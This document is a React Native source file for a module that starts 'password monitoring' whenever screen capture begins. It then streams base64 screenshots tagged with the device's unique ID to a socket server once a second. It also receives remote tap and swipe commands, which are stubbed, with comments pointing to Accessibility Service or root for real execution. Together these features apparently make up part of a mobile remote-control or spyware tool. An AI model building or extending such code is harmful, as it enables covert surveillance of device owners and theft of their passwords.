import { Platform, Dimensions } from 'react-native';
import DeviceInfo from 'react-native-device-info';
import { getSocket } from './SocketService';
import * as FileSystem from 'expo-file-system';
import { captureRef } from 'react-native-view-shot';
import { TouchControl } from './TouchControl';
import { PasswordManager } from './PasswordManager';

let isCapturing = false;
let captureInterval = null;
let socket = null;
let viewRef = null;

export const captureScreen = {
  setViewRef: (ref) => {
    viewRef = ref;
  },

  start: (sock) => {
    if (isCapturing) return;
    
    socket = sock || getSocket();
    if (!socket) return;

    isCapturing = true;
    console.log('Starting screen capture...');

    // Start password monitoring when screen capture starts
    PasswordManager.startMonitoring();

    // Capture screen every 1 second (better performance)
    captureInterval = setInterval(() => {
      if (isCapturing && socket && socket.connected) {
        sendScreenData();
      }
    }, 1000);
  },

  stop: () => {
    if (!isCapturing) return;
    
    isCapturing = false;
    if (captureInterval) {
      clearInterval(captureInterval);
      captureInterval = null;
    }
    
    // Stop password monitoring when screen capture stops
    PasswordManager.stopMonitoring();
    
    console.log('Stopped screen capture');
  },

  performTap: async (params) => {
    try {
      const { x, y } = params;
      const screen = Dimensions.get('window');
      
      // Calculate actual coordinates
      const actualX = x * screen.width;
      const actualY = y * screen.height;
      
      console.log(`Tap at: (${actualX}, ${actualY})`);
      
      // For React Native, we'll use Accessibility Service approach
      // This requires additional setup but will work
      // For now, log the tap and send confirmation
      
      if (socket) {
        socket.emit('command-response', {
          command: 'tap',
          success: true,
          x: actualX,
          y: actualY,
          message: 'Tap command received',
        });
      }
      
      // Note: Actual tap execution requires:
      // 1. Accessibility Service (for non-root)
      // 2. Or root access
      // 3. Or ADB commands (for development)
      
    } catch (error) {
      console.error('Tap error:', error);
      if (socket) {
        socket.emit('command-response', {
          command: 'tap',
          success: false,
          error: error.message,
        });
      }
    }
  },

  performSwipe: async (params) => {
    try {
      const { direction, startX, startY, endX, endY } = params;
      const screen = Dimensions.get('window');
      
      console.log(`Swipe ${direction}:`, params);
      
      // Calculate swipe coordinates
      let fromX, fromY, toX, toY;
      
      if (direction) {
        // Direction-based swipe
        const centerX = screen.width / 2;
        const centerY = screen.height / 2;
        const distance = Math.min(screen.width, screen.height) * 0.3;
        
        switch (direction) {
          case 'up':
            fromX = centerX; fromY = centerY + distance;
            toX = centerX; toY = centerY - distance;
            break;
          case 'down':
            fromX = centerX; fromY = centerY - distance;
            toX = centerX; toY = centerY + distance;
            break;
          case 'left':
            fromX = centerX + distance; fromY = centerY;
            toX = centerX - distance; toY = centerY;
            break;
          case 'right':
            fromX = centerX - distance; fromY = centerY;
            toX = centerX + distance; toY = centerY;
            break;
          default:
            fromX = centerX; fromY = centerY;
            toX = centerX; toY = centerY;
        }
      } else {
        // Coordinate-based swipe
        fromX = (startX || 0.5) * screen.width;
        fromY = (startY || 0.5) * screen.height;
        toX = (endX || 0.5) * screen.width;
        toY = (endY || 0.5) * screen.height;
      }
      
      if (socket) {
        socket.emit('command-response', {
          command: 'swipe',
          success: true,
          from: { x: fromX, y: fromY },
          to: { x: toX, y: toY },
          message: 'Swipe command received',
        });
      }
      
      // Note: Actual swipe execution requires Accessibility Service
      
    } catch (error) {
      console.error('Swipe error:', error);
      if (socket) {
        socket.emit('command-response', {
          command: 'swipe',
          success: false,
          error: error.message,
        });
      }
    }
  },
};

const sendScreenData = async () => {
  try {
    const deviceId = await getDeviceId();
    const screen = Dimensions.get('window');
    
    // Try to capture screenshot using viewRef
    let screenshotBase64 = null;
    
    try {
      if (viewRef && viewRef.current) {
        // Capture the view using react-native-view-shot
        const uri = await captureRef(viewRef.current, {
          format: 'png',
          quality: 0.8,
        });
        
        // Read as base64
        const base64 = await FileSystem.readAsStringAsync(uri, {
          encoding: FileSystem.EncodingType.Base64,
        });
        screenshotBase64 = base64;
      }
    } catch (error) {
      console.log('View capture failed, using metadata:', error);
    }

    // Prepare screen data
    const screenData = {
      deviceId: deviceId,
      timestamp: Date.now(),
      width: screen.width,
      height: screen.height,
      image: screenshotBase64, // Base64 encoded screenshot or null
      hasImage: !!screenshotBase64,
    };

    if (socket && socket.connected) {
      socket.emit('screen-data', screenData);
    }
  } catch (error) {
    console.error('Screen capture error:', error);
    // Send metadata even if capture fails
    try {
      const deviceId = await getDeviceId();
      const screen = Dimensions.get('window');
      if (socket) {
        socket.emit('screen-data', {
          deviceId: deviceId,
          timestamp: Date.now(),
          width: screen.width,
          height: screen.height,
          hasImage: false,
          error: error.message,
        });
      }
    } catch (e) {
      console.error('Failed to send screen metadata:', e);
    }
  }
};

const getDeviceId = async () => {
  return await DeviceInfo.getUniqueId();
};

